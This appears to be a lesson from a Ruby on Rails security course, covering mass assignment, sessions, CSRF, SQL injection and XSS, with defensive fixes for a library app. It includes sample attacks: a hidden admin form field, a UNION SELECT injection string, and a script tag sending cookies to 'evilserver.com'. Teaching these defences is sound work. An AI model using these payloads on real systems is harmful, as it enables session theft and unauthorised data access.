## Security Intro

The web is a hostile place. If you've ever looked at the access logs of an application running on the Internet, you will see daily attack attempts. Granted, they are mostly not very sophisticated - just automated tools trying to exploit common vulnerabilities in software like PHPMyAdmin - but the point is that there will always be someone trying to break into your system. The more popular and well-known your service, the more attack attempts you will have to countermeasure.

Furthermore, the game is rigged: In order to be successful, you will have to successfully defend against all attackers, all the time. For the attackers it just requires one successful attempt to make huge damage to your business.

### Attacker Motivation

So what are these attackers after?

* _Financial gain_ - Probably the most obvious one. If you store credit card numbers, for example, an attacker can try to steal them in order to abuse them. Also things like email addresses can be sold by attackers to spammers.
* _Identity theft_ - Pretending to be someone else (after stealing their credentials), for example to purchase goods with someone else's money, or to engage in criminal activity in someone else's name.
* _Defacement_ - Many political and ideological sites are attacked in order to ridicule or counterpoint the material on their websites.
* _Revenge_ - An interesting one because is so dangerous. For example a laid off, disgruntled employee may take advantage of their insight into a system in order to attack it.
* _Hacker cred_ - Many attacks are simply made so that the attackers gain reputation in the black hat hacker community.

### Security on Rails

A web framework like Rails has many common security countermeasures built-in. However, it is important to understand what they are so that they can be used effectively.

There are also many classes of security countermeasures which a framework cannot do, but need to be done by each application development team individually. 

Today we will look at some of the most important security threats and their countermeasures, which will give you a solid basis on which to build secure Rails applications.

## Mass Assignment

We will first look at something called "mass assignment". This is currently a very hot topic in the Rails community, because of an attack that was made against Github a couple of weeks ago.

What happened is that an attacker exploited the mass assignment vulnerability in Rails (Github is built with Rails) to upload their public SSH key to projects where they should not have access. They were then able to push commits to these projects, including Rails core itself.

If you are a Github user, you received an email a couple of weeks ago, telling you to confirm all your SSH public keys before you could continue using them. This was related to this attack, it was Github's precaution measure to make sure no one else had taken advantage of the vulnerability.

So, what's going on here?

If we look at our controllers, particularly the create and update actions may have code like this:

    @user = User.new(params[:user])
    
What's going on there is that we are taking whatever is in the :user hash of the parameters, and _mass assigning_ that date into the attributes of the user. So, whatever comes from the form in the browser is assigned. This is a nice shortcut - but it may be a little _too_ nice.

Many models may have fields in them that should be restricted. For example, a User may have an _admin_ attribute, which denotes whether the user is an administrator or not. Reservations may have a user_id attribute, which tells who it belongs to. We want to control the values these attributes get.

But, coming from the web, the HTTP request may contain any values. It is very easy for an attacker to manipulate the incoming data to contain whatever they wish. You don't even need special tools for this, for example the Chrome developer tools contain this possibility:

* Go to the sign up form page
* In Chrome dev tools, find the form in the Elements tab
* Right click, and select "Edit as HTML"
* Add the value <input type="hidden" name="user[admin]" value="true"/>
* Post the form, see the server logs.

Rails does have a countermeasure for this attack, but it is not enabled by default (it may be in Rails 4 because of the publicity this has received).

What mass assignment means is being able to pass attributes to models in hashes, through:

* Constructors
* attributes=
* update_attributes()

If mass assignment is prevented, the attribute can only be updated via explicit setters, like:

    user.admin = true

The is to prevent mass assigning attributes by default, and then explicitly telling Rails one by one which attributes should actually be possible to mass assign. And enabling this is our first exercise.

### Solution to Exercise 1: Mass assignment prevention

First, if we add the following line to config/application.rb:

    config.active_record.whitelist_attributes = true
    
If we try to create a book, we'll see that it's not accepting any attributes from the book form. Also, many of our functional tests are failing.

We need to mark the fields we want as accessible in the Book model:

    attr_accessible :title, :authors, :isbn, :description, :cover_url

With reservations, we don't actually want to make any fields mass-assignable, so we need to refactor our code a bit.
In the reservation model, we need to replace the update_attributes call with an explicit attribute setting and call to save:

    def free
      self.state = 'free'
      self.save
    end

In ReservationsController, we need to set the user explicitly instead of passing it in the constructor:

    @reservation = @book.reservations.new
    @reservation.user = current_user

In ReservationTest, when making a copy, we should do it via the factory instead, since it doesn't use mass assignment:

    copy = Factory.build(:reservation, reservation.attributes)

The same is also true for Taggings, we just need to refactor the test:

    new_tagging = Factory.build(:tagging, tag: @tagging.tag, book: @tagging.book)


## Exposing data via APIs

Rails makes it very easy to build JSON or XML based APIs by just using the to_json or to_xml objects that are present in ActiveRecord objects, arrays, and hashes. However, similarly to mass assignment, these methods expose _all_ attributes of an object, which may be too much in many cases. There may be attributes in our models that we don't want anyone to see.

For example, if we look at making a reservation, the Ajax response contains the reservation and the associated user as JSON objects. The JSON contains attributes of the user like password\_digest. In this case this is not a disaster, since this is the _current user_, so people can only see their own password digest. Also, it is just a digest and the original password cannot be restored from it in any practical way.

Be that as it may, we still would not like to show that. We want to give the attackers as little rope as possible, and exposing data like this is probably not a good idea even if we don't see any direct way of exploiting it. 

As we have discussed before, we can customize the JSON output by passing configuration options to the to_json method we are calling in ReservationsController#create. This would work perfectly fine. But there is also an arguably better way, and that is to define these rules in the model.

Similarly to attr\_accessible, we can also affect the JSON, XML, and other serialized representations of our models by overriding a method called serializable\_hash. This method should return a hash of those attributes that we want to be included in the JSON or XML representation. What Rails will actually serialize is not the ActiveRecord object, but the return value of serializable\_hash, which in the default implementation includes all attributes.

Let's first make a unit test which checks that when we serialize a user to JSON, it does include the email but not the password digest. We'll do this by adding a new context to test/unit/user_test.rb:

    context "serializing" do
  
      setup do
        @user = Factory(:user, email: 'info@eficode.fi', password_digest: 'aabbcc')
      end
  
      should "serialize email" do
        assert_match /info@eficode.fi/, @user.to_json
      end
  
      should "not serialize password digest" do
        assert_no_match /aabbcc/, @user.to_json
      end
  
    end

And then we can just implement the serializable\_hash method in app/models/user.rb:

    def serializable_hash(options = {})
      {id: id, email: email}
    end

The options argument will have things like :only and :except keys passed from the controller. A more sophisticated implementation of serializable\_hash might take those into account.

With this change, we are only getting the id and the email of the user when we look at the JSON response for making a reservation.

## Exposed Session

The session is a very important concept in most web applications, including our library system. It is the mechanism with which the application remembers who the currently logged in user is.

The session is stored in a session cookie, which is basically a String which is transmitted in each HTTP request the browser makes to the application. We can see it in the network traffic in the browser:

* In Chrome dev tools, open the Network tab
* Open any page in the library application
* Click on one of the requests on the left
* In the headers tab and the Request Headers section, find the Cookie header. It contains the _library_session cookie.

By default, Rails stores the user's session data in the cookie, and encodes it using Base64. It does not encrypt it in anyway. In some cases this could be a problem, because any user of the application can easily see what the cookie contains:

* Copy the value of the _library_session cookie to the clipboard
* Launch irb from the command line
* require "base64"
* Base64.decode64("[paste cookie value here]")
* You will see the contents of the session cookie.

Rails does protect these cookies from tampering, by calculating a checksum, so a user cannot change any of these values to something else. However, even seeing them can be problematic in some situations. This is why we usually do not use cookie based sessions.

What we do instead is we store the session contents in the database, and only but a _key_ which identifies the session in the session cookie. Then, on each request, the session contents that match the key in the cookie are loaded from the database. Rails has built-in support for this kind of session storage, but it is not enabled by default. So we will enable it now.

First, open config/initializers/session_store.rb. Comment the line that's currently uncommented (which enables the cookie based store), and then uncomment the last line (which activates the active record store).

We need a database table for the sessions as well. Rails includes a generator for a database migration for this, so let's run that:

    rails generate session_migration
     
If we look at the generated migration, we see that it adds a table called sessions, which just includes a session_id, and a data column into which the session data will be serialized. Let's run the migrations to get this table added:

    rake db:migrate
    
Now if we restart the rails server and go to the application, it will use the database backed sessions. If you look at the request headers now, you will see a cookie called _session_id. This is what Rails now uses to track the session. In the sessions table in the database will be a row that corresponds to that session id.

Now we have the sessions in the database - everything works exactly as before except that no session data is ever sent to the browser.

## Session Hijack

Even if we have the session in the database, the session cookie is still vulnerable. The session cookie is what identifies the user, if an attacker gets hold of someone else's session cookie, they can pretend to be that user, and the application has no way of knowing! This family of attacks is known as session hijacking.

### SSL

One of the most common ways to hijack a session is to intercept traffic in an insecure wireless network. When you are browsing the web in any publicly available wireless network, for example in a café, your session may be hijacked by someone else using the same network!

This type of attack became very popular about a year ago when the Firesheep tool was released. Firesheep makes it very easy for anyone to steal other people's sessions when using Facebook, Twitter, or other popular web applications!

The solution to attacks like these is to always use secure https connections. You should always use services like Facebook through https so no one can steal your identity.

Furthermore, it is usually a good idea to enable https for the applications we build ourselves. However, this is not usually done in Rails, but instead in the configuration settings of the server we're deploying to (Apache, Nginx, or similar). So we will not talk much about https on this course, we just want to emphasize you will want to do this when deploying Rails applications, because it doesn't take much effort and makes a huge difference from a security perspective.

Heroku provides https access for all applications. So if you're deploying to Heroku, you can access the application also via the https:// protocol. 

What we can do with Rails in situations like Heroku where both http and https are enabled, is to configure Rails so that it will not accept insecure http requests at all - only https. Open config/environments/production.rb, and uncomment the line that says:

    config.force_ssl = true

### Session expiration

One other way to mitigate the effects of session hijacks is to expire sessions after some time frame. This way, if someone does get hold of someone else's session, they may not be able to abuse it before the server expires the session. This also helps situations where someone is using our app on a public computer - in a library, for example - and forgets to log out.

By default Rails does not expire sessions. However, we can add expiration quite easily, by adding a timestamp to the session object, and then checking it on each request. So let's implement session expiration so that a user is automatically logged out when they haven't used the application for 15 minutes.

In ApplicationController, right after the authorize filter and before the set\_locale filter, add a new filter check\_session\_timeout:

    before_filter :authorize
    before_filter :check_session_timeout
    before_filter :set_locale

Then implement this filter method as a private method:

    def check_session_timeout
      if session[:last_seen].nil? || session[:last_seen] > 15.minutes.ago
        session[:last_seen] = Time.now
      else
        reset_session
        redirect_to new_session_path
      end
    end

We're basically checking the :last_seen key in the session. If there isn't one, or if there is one that is from the last 15 minutes, we just update it to the current time. If there is one that is older than 15 minutes, we reset the user's session and send them back to the login page.

Note that with this scheme, the session rows may be left in the database even after they have timed out. It is usually a good idea to add an additional scheduled background job, which occasionally removes old session rows from the database, so that the session table will not grow too large.

## Session Fixation

One other way to hijack someone's session is for the attacker to first generate a session id for _themselves_, for example by loading the application login page, and then sneaking their session id to be the session id of someone else, for example by exploiting an insecure wireless network. When the person whose session id has been fixated in this way, and they log in, the attacker can use this session id with the logged in user's privileges.

A good way to mitigate this is to reset the user's session when they log in. More generally, it is a good idea to always reset a user's session when their _authorization level changes_.

So let's reset the session during login. In SessionsController#create, just before we assign the user id to the session, let's first reset the session:

    reset_session
    
## Cross-Site Request Forgery

Apart from session hijacking or fixation, one other way to take advantage of someone else's session in a web application is to build an external website, which takes advantage of the fact that a user may have an active session on some other website.

For example, someone might build a website, which includes a form that issues a POST request to some other application. When that form is submitted, the user can unknowingly execute an operation on the vulnerable website, because the browser will happily submit the form to another website.

Rails has built-in support for mitigating this threat. It does so by using a so called "CSRF token" in each form and any non-GET request made to the application. Rails stores this CSRF token in each user's session, and also adds it as a hidden input field to each form. When the form is submitted, it will check that the token in the input field matches the one in the session.

This means that an external party cannot successfully build a form that can submit to the application, because they will not have the CSRF token available, and thus Rails will not accept that request.

In Rails this is built-in, and we can see the CSRF token in action by looking at the HTML source of any form in the web application, which has been generated by one of the Rails form helpers. It will include a hidden field for the CSRF token.

So, to keep your application secure from CSRF, all you need to do is to make use of this facility in Rails, and not disable it. Sometimes it can be tempting to disable CSRF, for example in custom JavaScript/Ajax code. It is highly recommended to write the JavaScript code so that it makes use of the CSRF token instead. All of the Ajax requests we have build make use of the CSRF token, because the Rails jQuery integration library does so.

## Privilege Escalation

One very common vulnerability in Rails applications is ActiveRecord finders that have not been secured correctly. For example, when we implemented authorization, we built the reservation freeing with a finder like this:

    @reservation = @book.reservations.where(id: params[:id], user_id: current_user.id).first

The user_id parameter is not required from a functional point of view, it would work just as well with just the id because it is unique:

    @reservation = @book.reservations.where(id: params[:id]).first
    
But this approach would have the vulnerability that a person could massage the incoming HTTP request so that it includes the id of some other reservation - that may belong to someone else! Thus we include the user_id, which we take from the session, so the user cannot influence it. 

Whenever we are manipulating data that belongs to some user or group, we should use finders that scope the data exclusively to that user or group, and parameterize the query so that the user or group id comes from the session, and not from the web request. With has_many and belongs_to this is quite easy since we can scope the query directly to the owning user record, by doing something like this:

    @user = User.find(session[:user_id])
    @reservation = @user.reservations.find(...)
    
## SQL Injection

One other very common attack vector, which Rails takes care of is called SQL injection. Basically, an attacker can send a specially prepared string to a web application, which tries to make its SQL queries do something they were not supposed to do. 

Although Rails automatically protects us from SQL injection, it will only do so when we construct our queries correctly. For example, returning to our previous example for loading the reservation:

    @book.reservations.where(id: params[:id], user_id: current_user.id)
    
By constructing the SQL query using the Rails query helpers, SQL injection is prevented because Rails will automatically correctly escape the parameters. However, it is also possible in Rails to construct the whole SQL query or parts of it manually, by doing something like this:

    @book.reservations.where("id = #{params[:id]} AND user_id = #{current_user.id}")
    
Here we are constructing the SQL snippet as a String, and Rails has no way of knowing what parts should be the parameters and what should be part of the query. In this case, someone could send something like this as the value of the id parameter:

    6 UNION SELECT * FROM reservations WHERE id = 7

Rails would happily send that query to the database as SQL. And this is still fairly basic, there are a lot more sophisticated ways of crafting SQL injection attacks, which you will find in our resource link list.

## Cross-site scripting

Cross-site scripting is a vulnerability that has plagued web applications for a long time. Similarly to SQL injection, cross-site-scripting is basically about injecting _JavaScript_ to the application, in a way that exposes some other user's private data or functionality.

The canonical example of cross-site scripting (XSS), is that a user injects a script tag to a text field, which creates an image tag that loads an image from a hostile server. In the query parameters of the image tag, the attacker writes the user's cookies:

    <script>document.write('<img src="http://evilserver.com/img.png?q="'+document.cookie);</script>

When the hostile server gets that request, it will also get information about the user's cookies, one of which could be their session identifier!

Rails has two mechanisms with which an attack like this is mitigated:

Firstly in ERB and other templating systems, all parts of the page that come from the ERB tags <%= %> are considered to be potentially hostile. They are automatically cleaned up so that any injection attempts are prevented.

You can check this by, for example, adding a book with the name:

    <script>window.alert('evil');</script>

Sometimes this can get in the way, if you actually have some dynamic HTML code you want to output from <%= %>. The way you can turn off this sanitizing of input is to mark the String as HTML safe, which you can do by calling the method _html\_safe_ on it. So instead of doing:

    <%= my_variable %>
    
you can do
    
    <%= my_variable.html_safe %>
    
If you try this in the book titles of the book listing, for example, the hostile book added above will trigger a JavaScript alert window - people can inject JavaScript code to your site! This is why it is highly discouraged to use html\_safe except when you are absolutely sure the string that will be outputted does not have any input that comes from the users or some other systems, but is only generated by the application itself.

The other security mechanism that helps in preventing this "steal cookies with an image tag" attack, is that Rails marks its HTTP session cookie has "HttpOnly", which basically means that the browser will not make it available to JavaScript code at all. You can see this by inspecting the "Set-Cookie" response header of the login request. You can also try evaluating the expression "document.cookie" in the JavaScript console, and seeing that it does not return the session cookie.

It is highly encouraged that you also enable the HttpOnly flag to any other cookies you may use in your application. If you don't, the cookies may be suspectible to cross site scripting attacks.

## Security Updates

One of the easiest ways to sustain application security is to keep up with security updates that are released to the platform, frameworks, and libraries we are using.

In Rails applications, the most significant updates are usually to the Rails framework and to Ruby itself. Of course, you should also track updates to all the gems you are using, to see what happens in those projects and whether they make updates related to security.

For the Rails framework, the Rails blog is a good source of security related information. There is also a Rails security mailing list, which you can find in our resources.
For Ruby, ruby-lang.org is the official source for security updates, and particularly the "News" and "Security" sections are relevant from this perspective.

For gems you use, it is often a good idea to "Follow" their projects on Github. On each project's page, there is a "Follow" button. If you click it, you will be added to the follower list of that project, and you will see what they get up to on the Github front page when you are logged in. You can also subscribe the Atom feed for all the projects you follow by clicking the News feed button on the top right corner of the Github front page.
   
# References

* [Ruby on Rails Security Guide](http://guides.rubyonrails.org/security.html)
* [The OWASP Top 10, the top ten web security vulnerabilities](https://www.owasp.org/index.php/Top_10_2010-Main)

* [Mass Assignment Security methods](http://api.rubyonrails.org/classes/ActiveModel/MassAssignmentSecurity/ClassMethods.html)
* [Article about mass assignment security](http://blog.mhartl.com/2008/09/21/mass-assignment-in-rails-applications/)
* [Github's response to the exploited mass assignment security vulnerability](https://github.com/blog/1068-public-key-security-vulnerability-and-mitigation)

* [Active Record serialization options](http://api.rubyonrails.org/classes/ActiveRecord/Serialization.html)

* [Active Record Session Store](http://api.rubyonrails.org/classes/ActiveRecord/SessionStore.html)

* [Should all web traffic be encrypted?](http://www.codinghorror.com/blog/2012/02/should-all-web-traffic-be-encrypted.html)
* [Configuring Rails 3 to use HTTPS and SSL](http://www.simonecarletti.com/blog/2011/05/configuring-rails-3-https-ssl/)
* [SSL on Heroku](https://devcenter.heroku.com/articles/ssl)

* [Cookies in Rails](http://api.rubyonrails.org/classes/ActionDispatch/Cookies.html)
* [Ruby Base64 Library](http://www.ruby-doc.org/stdlib-1.9.3/libdoc/base64/rdoc/index.html)

* [The Firesheep session hijacking tool](http://codebutler.com/firesheep)

* [SQL Injection Wikipedia article](http://en.wikipedia.org/wiki/SQL_injection)
* [SQL Injection cheatsheet](http://ferruh.mavituna.com/sql-injection-cheatsheet-oku/)
* [The Active Record Query Interface (doing SQL in a safe way)](http://guides.rubyonrails.org/active_record_querying.html)

* [Cross-site scripting (XSS) Wikipedia article](http://en.wikipedia.org/wiki/Cross-site_scripting)
* [XSS Cheatsheet](http://ha.ckers.org/xss.html)
* [RailsCast: XSS Protection in Rails 3](http://railscasts.com/episodes/204-xss-protection-in-rails-3)


* [The Ruby on Rails blog](http://weblog.rubyonrails.org/)
* [The Ruby on Rails security mailing list](https://groups.google.com/forum/?fromgroups#!forum/rubyonrails-security)
* [ruby-lang.org news](http://www.ruby-lang.org/en/news/)
* [ruby-lang.org security page](http://www.ruby-lang.org/en/security/)

